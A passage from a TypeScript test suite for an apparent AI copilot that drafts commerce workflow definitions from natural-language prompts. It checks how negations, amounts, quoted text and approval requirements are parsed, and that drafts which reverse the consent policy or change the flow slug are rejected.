            { from: 'br', port: 'true', to: 'bad' },
            { from: 'br', port: 'false', to: 'good' },
          ],
        },
      }),
    },
  );
  assert.equal(deepBadExpr.ok, false);

  const badDedupeKeyUnvisited = await generateSchemaLockedFlowDraft(
    { prompt: 'Bad dedupe key in unvisited branch' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'bad-dedupe-key',
          title: 'Bad dedupe key',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [
            { id: 'br', type: 'branch', condition: { op: 'eq', path: 'trigger.go', value: true } },
            { id: 'dd', type: 'dedupe', items: { $expr: 'trigger.items' }, key: 'length(loop.item.id)' },
            { id: 'good', type: 'noop' },
          ],
          edges: [
            { from: 'start', port: 'out', to: 'br' },
            { from: 'br', port: 'true', to: 'dd' },
            { from: 'br', port: 'false', to: 'good' },
          ],
        },
      }),
    },
  );
  assert.equal(badDedupeKeyUnvisited.ok, false);

  for (const consentPrompt of [
    'Do not change the consent policy.',
    'Keep cancelOnWithdrawal enabled.',
    'Never, ever disable cancelOnWithdrawal.',
  ]) {
    const reversalAttempt = await generateSchemaLockedFlowDraft(
      { prompt: consentPrompt, currentFlow: callerFlow },
      {
        manifests: estateManifests,
        validator,
        provider: () => ({
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'immutable-baseline',
            title: 'Immutable baseline',
            tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: false } },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [{ id: 'n', type: 'noop' }],
            edges: [{ from: 'start', port: 'out', to: 'n' }],
          },
        }),
      },
    );
    assert.equal(reversalAttempt.ok, false, `Expected consent reversal rejected for: ${consentPrompt}`);
  }

  const falseBaselineFlow = {
    ...callerFlow,
    tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: false } },
  };
  const negatedEnableReversal = await generateSchemaLockedFlowDraft(
    { prompt: 'Never, ever enable cancelOnWithdrawal.', currentFlow: falseBaselineFlow },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'immutable-baseline',
          title: 'Immutable baseline',
          tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: true } },
          trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
          nodes: [{ id: 'n', type: 'noop' }],
          edges: [{ from: 'start', port: 'out', to: 'n' }],
        },
      }),
    },
  );
  assert.equal(negatedEnableReversal.ok, false);

  for (const abbrevApprovalPrompt of [
    'When an order is created, hold fulfillment but never, even for U.S. orders, skip human approval.',
    'When an order is created, hold fulfillment but never, e.g. for small orders, skip human approval.',
  ]) {
    const abbrevDraft = await generateSchemaLockedFlowDraft(
      { prompt: abbrevApprovalPrompt },
      { manifests: estateManifests, validator },
    );
    assert.equal(abbrevDraft.ok, true, `Expected approved draft for: ${abbrevApprovalPrompt}`);
    if (abbrevDraft.ok) {
      assert.equal(abbrevDraft.definition.nodes.some(n => n.type === 'approval'), true);
      assert.equal(abbrevDraft.definition.nodes.some(n => n.type === 'branch'), false);
    }
  }

  const decimalApprovalNoSpuriousBranch = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment but never, even for orders of $100.00, skip human approval.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(decimalApprovalNoSpuriousBranch.ok, true);
  if (decimalApprovalNoSpuriousBranch.ok) {
    assert.equal(decimalApprovalNoSpuriousBranch.definition.nodes.some(n => n.type === 'approval'), true);
    assert.equal(decimalApprovalNoSpuriousBranch.definition.nodes.some(n => n.type === 'branch'), false);
  }

  for (const blockedConsentPrompt of [
    'Never, even for U.S. orders, disable cancelOnWithdrawal.',
    'Never disable cancelOnWithdrawal or turn off withdrawal cancellation.',
  ]) {
    const blockedConsent = await generateSchemaLockedFlowDraft(
      { prompt: blockedConsentPrompt, currentFlow: callerFlow },
      {
        manifests: estateManifests,
        validator,
        provider: () => ({
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'immutable-baseline',
            title: 'Immutable baseline',
            tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: false } },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [{ id: 'n', type: 'noop' }],
            edges: [{ from: 'start', port: 'out', to: 'n' }],
          },
        }),
      },
    );
    assert.equal(blockedConsent.ok, false, `Expected blocked consent disable for: ${blockedConsentPrompt}`);
  }

  const contrastEnableConsent = await generateSchemaLockedFlowDraft(
    { prompt: 'Do not send email, but enable cancelOnWithdrawal.', currentFlow: falseBaselineFlow },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'immutable-baseline',
          title: 'Immutable baseline',
          tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: true } },
          trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
          nodes: [{ id: 'n', type: 'noop' }],
          edges: [{ from: 'start', port: 'out', to: 'n' }],
        },
      }),
    },
  );
  assert.equal(contrastEnableConsent.ok, true);

  const neverEverWrite = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, look up the order and never, ever hold fulfillment.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(neverEverWrite.ok, true);
  if (neverEverWrite.ok) {
    assert.equal(neverEverWrite.definition.nodes.some(n => n.type === 'connect_tool'), false);
  }

  const commaAmountDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order over $1,000.00 is created, look up the order and hold fulfillment.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(commaAmountDraft.ok, true);
  if (commaAmountDraft.ok) {
    const branchNode = commaAmountDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(branchNode?.condition, { op: 'gt', path: 'steps.load_context.output.total_cents', value: 100000 });
    const skipNoop = commaAmountDraft.definition.nodes.find(n => n.id === 'skip_branch');
    assert.equal(skipNoop?.output, undefined);
  }

  const slugRedirectAttempt = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, look up the order.', currentFlow: callerFlow },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'other-existing-flow',
          title: 'Redirected flow',
          tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: true } },
          trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
          nodes: [{ id: 'n', type: 'noop' }],
          edges: [{ from: 'start', port: 'out', to: 'n' }],
        },
      }),
    },
  );
  assert.equal(slugRedirectAttempt.ok, false);
  if (!slugRedirectAttempt.ok) {
    assert.ok(slugRedirectAttempt.findings?.some(f => f.rule === 'COPILOT_SLUG_MISMATCH'));
  }

  const nestedNonNodeDedupeData = await generateSchemaLockedFlowDraft(
    { prompt: 'Return metadata object with type dedupe' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'non-node-dedupe-data',
          title: 'Non-node dedupe data',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{ id: 't', type: 'transform', output: { meta: { type: 'dedupe', field: 'a-b' } } }],
          edges: [{ from: 'start', port: 'out', to: 't' }],
        },
      }),
    },
  );
  assert.equal(nestedNonNodeDedupeData.ok, true);

  const kernel = await initKernel();

  const coordApprovalDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment, do not send email, and require human approval.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(coordApprovalDraft.ok, true);
  if (coordApprovalDraft.ok) {
    assert.equal(coordApprovalDraft.definition.nodes.some(n => n.type === 'approval'), true);
    assert.equal(kernel.validateFlow(coordApprovalDraft.definition).valid, true);
  }

  const commaOrConsentBlocked = await generateSchemaLockedFlowDraft(
    { prompt: 'Never disable cancelOnWithdrawal, or turn off withdrawal cancellation.', currentFlow: callerFlow },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'immutable-baseline',
          title: 'Immutable baseline',
          tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: false } },
          trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
          nodes: [{ id: 'n', type: 'noop' }],
          edges: [{ from: 'start', port: 'out', to: 'n' }],
        },
      }),
    },
  );
  assert.equal(commaOrConsentBlocked.ok, false);

  const parentheticalHoweverWrite = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, look up the order, never, however tempting, hold fulfillment.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(parentheticalHoweverWrite.ok, true);
  if (parentheticalHoweverWrite.ok) {
    assert.equal(parentheticalHoweverWrite.definition.nodes.some(n => n.type === 'connect_tool'), false);
    assert.equal(kernel.validateFlow(parentheticalHoweverWrite.definition).valid, true);
  }

  const parenAmountDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment (over $500).' },
    { manifests: estateManifests, validator },
  );
  assert.equal(parenAmountDraft.ok, true);
  if (parenAmountDraft.ok) {
    const br = parenAmountDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, { op: 'gt', path: 'steps.load_context.output.total_cents', value: 50000 });
    assert.equal(kernel.validateFlow(parenAmountDraft.definition).valid, true);
  }

  const gteSymbolDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment for orders >= $1,000.00.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(gteSymbolDraft.ok, true);
  if (gteSymbolDraft.ok) {
    const br = gteSymbolDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, { op: 'gte', path: 'steps.load_context.output.total_cents', value: 100000 });
    assert.equal(kernel.validateFlow(gteSymbolDraft.definition).valid, true);
  }

  const totalCentsNamingDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order over $1,000.00 using total_cents is created, hold fulfillment.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(totalCentsNamingDraft.ok, true);
  if (totalCentsNamingDraft.ok) {
    const br = totalCentsNamingDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, { op: 'gt', path: 'steps.load_context.output.total_cents', value: 100000 });
    assert.equal(kernel.validateFlow(totalCentsNamingDraft.definition).valid, true);
  }

  const approvalOnlyRejected = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, look up the order. Require human approval.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(approvalOnlyRejected.ok, false);

  const explicitTagDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, add the tag 'checked' to the order." },
    { manifests: estateManifests, validator },
  );
  assert.equal(explicitTagDraft.ok, true);
  if (explicitTagDraft.ok) {
    const act = explicitTagDraft.definition.nodes.find(n => n.type === 'connect_tool');
    assert.equal(act?.tool, 'commerce_add_order_tag');
    assert.equal((act?.args as Record<string, unknown>)?.tag, 'checked');
    assert.equal(kernel.validateFlow(explicitTagDraft.definition).valid, true);
  }

  const deterministicConsentEnable = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, look up the order, and enable cancelOnWithdrawal.', currentFlow: falseBaselineFlow },
    { manifests: estateManifests, validator },
  );
  assert.equal(deterministicConsentEnable.ok, true);
  if (deterministicConsentEnable.ok) {
    assert.equal(deterministicConsentEnable.definition.tenant.consentPolicy?.cancelOnWithdrawal, true);
    assert.equal(deterministicConsentEnable.diff.tenantChanged, true);
  }

  const pinOnlyDiff = computeFlowDiff(
    { ...callerFlow, pinData: { start: { a: 1 } } },
    { ...callerFlow, pinData: { start: { a: 2 } } },
  );
  assert.equal(pinOnlyDiff.pinDataChanged, true);

  const passiveApprovalDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment, do not send email, and human approval is required.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(passiveApprovalDraft.ok, true);
  if (passiveApprovalDraft.ok) {
    assert.equal(passiveApprovalDraft.definition.nodes.some(n => n.type === 'approval'), true);
    assert.equal(passiveApprovalDraft.definition.nodes.some(n => n.tool === 'commerce_hold_fulfillment'), true);
    assert.equal(kernel.validateFlow(passiveApprovalDraft.definition).valid, true);
  }

  const negatedListDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, never do any of the following: send email, issue a refund, and hold fulfillment.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(negatedListDraft.ok, true);
  if (negatedListDraft.ok) {
    assert.equal(negatedListDraft.definition.nodes.some(n => n.type === 'connect_tool'), false);
    assert.equal(kernel.validateFlow(negatedListDraft.definition).valid, true);
  }

  const totalCentsLtDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment if total_cents < 5000.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(totalCentsLtDraft.ok, true);
  if (totalCentsLtDraft.ok) {
    const br = totalCentsLtDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, { op: 'lt', path: 'steps.load_context.output.total_cents', value: 5000 });
    assert.equal(kernel.validateFlow(totalCentsLtDraft.definition).valid, true);
  }

  const usdPrefixDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment over USD 500.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(usdPrefixDraft.ok, true);
  if (usdPrefixDraft.ok) {
    const br = usdPrefixDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, { op: 'gt', path: 'steps.load_context.output.total_cents', value: 50000 });
    assert.equal(kernel.validateFlow(usdPrefixDraft.definition).valid, true);
  }

  const unresolvedEurCondition = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment over EUR 500.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(unresolvedEurCondition.ok, false);

  const webhookTagDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'On webhook, add a tag to the order.' },
    { manifests: estateManifests, validator },
  );
  if (webhookTagDraft.ok) {
    const act = webhookTagDraft.definition.nodes.find(n => n.type === 'connect_tool');
    const args = (act?.args ?? {}) as Record<string, unknown>;
    assert.deepEqual(args.order_id, { $expr: 'trigger.body.order_id' });
    assert.deepEqual(args.tag, { $expr: 'trigger.body.tag' });
    const missingSim = await simulateFlowDryRun(webhookTagDraft.definition, {
      triggerPayload: { body: {} },
      strictKernelExpr: true,
    });
    const missingArgs = (missingSim.steps.find(s => s.nodeId === act?.id)?.output as Record<string, unknown> | undefined)?.args;
    assert.deepEqual(missingArgs, { order_id: null, tag: null });
    const presentSim = await simulateFlowDryRun(webhookTagDraft.definition, {
      triggerPayload: { body: { id: 'wh_1', order_id: 'ord_99', tag: 'vip' } },
      strictKernelExpr: true,
    });
    const presentArgs = (presentSim.steps.find(s => s.nodeId === act?.id)?.output as Record<string, unknown> | undefined)?.args;
    assert.deepEqual(presentArgs, { order_id: 'ord_99', tag: 'vip' });
    assert.equal(kernel.validateFlow(webhookTagDraft.definition).valid, true);
  }

  const quotedActionTagDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, add the tag 'hold-fulfillment' to the order." },
    { manifests: estateManifests, validator },
  );
  assert.equal(quotedActionTagDraft.ok, true);
  if (quotedActionTagDraft.ok) {
    const act = quotedActionTagDraft.definition.nodes.find(n => n.type === 'connect_tool');
    assert.equal(act?.tool, 'commerce_add_order_tag');
    assert.equal((act?.args as Record<string, unknown>)?.tag, 'hold-fulfillment');
    assert.equal(kernel.validateFlow(quotedActionTagDraft.definition).valid, true);
  }

  const typoQuotedActionTagDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, add the tag \u201chold-fulfillment\u201d to the order.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(typoQuotedActionTagDraft.ok, true);
  if (typoQuotedActionTagDraft.ok) {
    const act = typoQuotedActionTagDraft.definition.nodes.find(n => n.type === 'connect_tool');
    assert.equal(act?.tool, 'commerce_add_order_tag');
    assert.equal((act?.args as Record<string, unknown>)?.tag, 'hold-fulfillment');
  }

  const contractionApprovalDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, hold fulfillment. Don't skip human approval. Don't send email." },
    { manifests: estateManifests, validator },
  );
  assert.equal(contractionApprovalDraft.ok, true);
  if (contractionApprovalDraft.ok) {
    assert.equal(contractionApprovalDraft.definition.nodes.some(n => n.type === 'approval'), true);
    assert.equal(contractionApprovalDraft.definition.nodes.some(n => n.tool === 'commerce_hold_fulfillment'), true);
  }

  const negatedOrListApprovalDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment, do not send email, SMS, or Slack, and require human approval.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(negatedOrListApprovalDraft.ok, true);
  if (negatedOrListApprovalDraft.ok) {
    assert.equal(negatedOrListApprovalDraft.definition.nodes.some(n => n.type === 'approval'), true);
    assert.equal(negatedOrListApprovalDraft.definition.nodes.some(n => n.tool === 'commerce_hold_fulfillment'), true);
  }

  const unavailableFieldRejected = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment if shipping_cents > 1000.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(unavailableFieldRejected.ok, false);

  const webhookHoldDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'On webhook, hold fulfillment for the order.' },
    { manifests: estateManifests, validator },
  );
  if (webhookHoldDraft.ok) {
    const holdNode = webhookHoldDraft.definition.nodes.find(n => n.tool === 'commerce_hold_fulfillment');
    assert.deepEqual(holdNode?.idempotencyKey, { $expr: 'str(trigger.body.id)' });
  }

  const dottedQuotedTagDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, add the tag 'hold-fulfillment.v2'. Do not hold fulfillment." },
    { manifests: estateManifests, validator },
  );
  assert.equal(dottedQuotedTagDraft.ok, true);
  if (dottedQuotedTagDraft.ok) {
    const act = dottedQuotedTagDraft.definition.nodes.find(n => n.type === 'connect_tool');
    assert.equal(act?.tool, 'commerce_add_order_tag');
    assert.equal((act?.args as Record<string, unknown>)?.tag, 'hold-fulfillment.v2');
  }

  const unavailableSuffixCondRejected = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment when shipping is $10 or more.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(unavailableSuffixCondRejected.ok, false);

  const noOxfordOrListApprovalDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment, do not send email, SMS or Slack, and require human approval.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(noOxfordOrListApprovalDraft.ok, true);
  if (noOxfordOrListApprovalDraft.ok) {
    assert.equal(noOxfordOrListApprovalDraft.definition.nodes.some(n => n.type === 'approval'), true);
    assert.equal(noOxfordOrListApprovalDraft.definition.nodes.some(n => n.tool === 'commerce_hold_fulfillment'), true);
  }

  const parenNegatedOrListDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, look up the order. Never perform these three actions (send email, issue a refund or credit, and hold fulfillment).' },
    { manifests: estateManifests, validator },
  );
  assert.equal(parenNegatedOrListDraft.ok, true);
  if (parenNegatedOrListDraft.ok) {
    assert.equal(parenNegatedOrListDraft.definition.nodes.some(n => n.type === 'connect_tool'), false);
  }

  const quotedConditionDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, hold fulfillment only when the condition 'order total is over $50.00' is met." },
    { manifests: estateManifests, validator },
  );
  assert.equal(quotedConditionDraft.ok, true);
  if (quotedConditionDraft.ok) {
    const br = quotedConditionDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, { op: 'gt', path: 'steps.load_context.output.total_cents', value: 5000 });
  }

  const quotedApprovalRuleDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, hold fulfillment. Enforce this rule: 'Require human approval before holding fulfillment (policy v2.0)'." },
    { manifests: estateManifests, validator },
  );
  assert.equal(quotedApprovalRuleDraft.ok, true);
  if (quotedApprovalRuleDraft.ok) {
    assert.equal(quotedApprovalRuleDraft.definition.nodes.some(n => n.type === 'approval'), true);
    assert.equal(quotedApprovalRuleDraft.definition.nodes.some(n => n.tool === 'commerce_hold_fulfillment'), true);
  }

  const quotedNoteDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, add a helpdesk note 'hold fulfillment'. Do not hold fulfillment." },
    { manifests: estateManifests, validator },
  );
  assert.equal(quotedNoteDraft.ok, true);
  if (quotedNoteDraft.ok) {
    const act = quotedNoteDraft.definition.nodes.find(n => n.type === 'connect_tool');
    assert.equal(act?.tool, 'helpdesk_add_internal_note');
  }

  const resumedConditionAfterNegDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment, do not send email, and require the order total to be over $50.00.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(resumedConditionAfterNegDraft.ok, true);
  if (resumedConditionAfterNegDraft.ok) {
    const br = resumedConditionAfterNegDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, { op: 'gt', path: 'steps.load_context.output.total_cents', value: 5000 });
  }

  const possessiveApprovalDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, hold fulfillment, do not send email, and require a manager's approval." },
    { manifests: estateManifests, validator },
  );
  assert.equal(possessiveApprovalDraft.ok, true);
  if (possessiveApprovalDraft.ok) {
    assert.equal(possessiveApprovalDraft.definition.nodes.some(n => n.type === 'approval'), true);
  }

  const closedParenNegatedListApprovalDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment. Do not perform these two actions (email or text the customer), and obtain human approval for the hold.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(closedParenNegatedListApprovalDraft.ok, true);
  if (closedParenNegatedListApprovalDraft.ok) {
    assert.equal(closedParenNegatedListApprovalDraft.definition.nodes.some(n => n.type === 'approval'), true);
    assert.equal(closedParenNegatedListApprovalDraft.definition.nodes.some(n => n.tool === 'commerce_hold_fulfillment'), true);
  }

  const parenConsentPreservedDraft = await generateSchemaLockedFlowDraft(
    {
      prompt: 'When an order is created, hold fulfillment. Never disable cancelOnWithdrawal (even temporarily) or ignore consent withdrawal.',
      currentFlow: callerFlow,
    },
    { manifests: estateManifests, validator },
  );
  assert.equal(parenConsentPreservedDraft.ok, true);
  if (parenConsentPreservedDraft.ok) {
    assert.equal(parenConsentPreservedDraft.definition.tenant.consentPolicy?.cancelOnWithdrawal, true);
  }

  const parenPassiveApprovalDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment, do not send email, and human approval (from a manager) is required.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(parenPassiveApprovalDraft.ok, true);
  if (parenPassiveApprovalDraft.ok) {
    assert.equal(parenPassiveApprovalDraft.definition.nodes.some(n => n.type === 'approval'), true);
  }

  const quotedPolicyTextDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, hold fulfillment. Enforce this policy text: 'Require human approval and only hold orders over $50.00'." },
    { manifests: estateManifests, validator },
  );
  assert.equal(quotedPolicyTextDraft.ok, true);
  if (quotedPolicyTextDraft.ok) {
    assert.equal(quotedPolicyTextDraft.definition.nodes.some(n => n.type === 'approval'), true);
    const br = quotedPolicyTextDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, { op: 'gt', path: 'steps.load_context.output.total_cents', value: 5000 });
  }

  const possessiveCommentApprovalDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, hold fulfillment only with a manager's approval recorded in Chris' comment." },
    { manifests: estateManifests, validator },
  );
  assert.equal(possessiveCommentApprovalDraft.ok, true);
  if (possessiveCommentApprovalDraft.ok) {
    assert.equal(possessiveCommentApprovalDraft.definition.nodes.some(n => n.type === 'approval'), true);
  }

  const compoundConditionDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment only if the order total is over $500, do not send email, and require the order to be unfulfilled.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(compoundConditionDraft.ok, true);
  if (compoundConditionDraft.ok) {
    const br = compoundConditionDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, {
      op: 'and',
      children: [
        { op: 'eq', path: 'steps.load_context.output.fulfillment_status', value: 'unfulfilled' },
        { op: 'gt', path: 'steps.load_context.output.total_cents', value: 50000 },
      ],
    });
  }

  const typoApostropheNoteDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, add a helpdesk note \u2018Hold fulfillment pending the manager\u2019s review\u2019. Do not hold fulfillment.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(typoApostropheNoteDraft.ok, true);
  if (typoApostropheNoteDraft.ok) {
    const act = typoApostropheNoteDraft.definition.nodes.find(n => n.type === 'connect_tool');
    assert.equal(act?.tool, 'helpdesk_add_internal_note');
  }

  const anyOfEmailsApprovalDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment. Do not send any of the emails (including reminders), and require human approval for the hold.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(anyOfEmailsApprovalDraft.ok, true);
  if (anyOfEmailsApprovalDraft.ok) {
    assert.equal(anyOfEmailsApprovalDraft.definition.nodes.some(n => n.type === 'approval'), true);
  }

  const negatedNoteApprovalDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, hold fulfillment with note 'Do not ship' only after human approval." },
    { manifests: estateManifests, validator },
  );
  assert.equal(negatedNoteApprovalDraft.ok, true);
  if (negatedNoteApprovalDraft.ok) {
    assert.equal(negatedNoteApprovalDraft.definition.nodes.some(n => n.type === 'approval'), true);
  }

  const quotedNoteAmountDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, hold fulfillment with note 'Free gift over $50' only if the order total is over $500." },
    { manifests: estateManifests, validator },
  );
  assert.equal(quotedNoteAmountDraft.ok, true);
  if (quotedNoteAmountDraft.ok) {
    const br = quotedNoteAmountDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, { op: 'gt', path: 'steps.load_context.output.total_cents', value: 50000 });
  }

  const urgentReviewOver500Draft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment for urgent review if the order total is over $500.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(urgentReviewOver500Draft.ok, true);
  if (urgentReviewOver500Draft.ok) {
    const br = urgentReviewOver500Draft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, { op: 'gt', path: 'steps.load_context.output.total_cents', value: 50000 });
  }

  const orConditionDraft = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment if the order is unfulfilled or if the order total is over $500.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(orConditionDraft.ok, true);
  if (orConditionDraft.ok) {
    const br = orConditionDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, {
      op: 'or',
      children: [
        { op: 'eq', path: 'steps.load_context.output.fulfillment_status', value: 'unfulfilled' },
        { op: 'gt', path: 'steps.load_context.output.total_cents', value: 50000 },
      ],
    });
  }

  const policyNoteDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, hold fulfillment. Enforce this policy note: 'Require human approval and only hold orders over $50.00'." },
    { manifests: estateManifests, validator },
  );
  assert.equal(policyNoteDraft.ok, true);
  if (policyNoteDraft.ok) {
    assert.equal(policyNoteDraft.definition.nodes.some(n => n.type === 'approval'), true);
    const br = policyNoteDraft.definition.nodes.find(n => n.type === 'branch');
    assert.deepEqual(br?.condition, { op: 'gt', path: 'steps.load_context.output.total_cents', value: 5000 });
  }

  const helpdeskNoteWithTextDraft = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, add a helpdesk note with text 'Hold fulfillment'." },
    { manifests: estateManifests, validator },
  );
  assert.equal(helpdeskNoteWithTextDraft.ok, true);
  if (helpdeskNoteWithTextDraft.ok) {
    const act = helpdeskNoteWithTextDraft.definition.nodes.find(n => n.type === 'connect_tool');
    assert.equal(act?.tool, 'helpdesk_add_internal_note');
  }

  const unresolvedVipTagRejected = await generateSchemaLockedFlowDraft(
    { prompt: "When an order is created, hold fulfillment only for orders tagged 'VIP'." },
    { manifests: estateManifests, validator },
  );
  assert.equal(unresolvedVipTagRejected.ok, false);
});
